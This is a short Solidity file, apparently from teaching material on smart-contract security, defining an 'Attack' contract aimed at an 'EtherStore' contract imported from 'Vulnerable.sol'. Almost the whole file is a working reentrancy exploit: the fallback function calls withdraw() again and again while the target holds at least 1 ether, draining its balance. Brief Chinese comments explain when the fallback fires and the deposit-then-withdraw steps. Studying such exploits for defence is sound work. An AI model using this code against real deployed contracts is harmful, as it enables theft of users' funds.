// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "./Vulnerable.sol";

contract Attack {
    EtherStore public etherstore;
    uint256 public constant AMOUNT = 1 ether;
    
    constructor(address _etherstoreAddress) {
        etherstore = EtherStore(_etherstoreAddress);
    } 

    // Fallback函数是在调用EtherStore提现ETH到这个地址的时候触发
    fallback() external payable {
        if (address(etherstore).balance >= AMOUNT) {
            etherstore.withdraw();
        }
    }

    function attack() external payable  {
        require(msg.value >= AMOUNT);
        etherstore.deposit{value: AMOUNT}(); // 存入1 ETH
        etherstore.withdraw(); // 尝试提取ETH
    }

    function getBalance() public view returns (uint256) {
        return address(this).balance;
    }
}
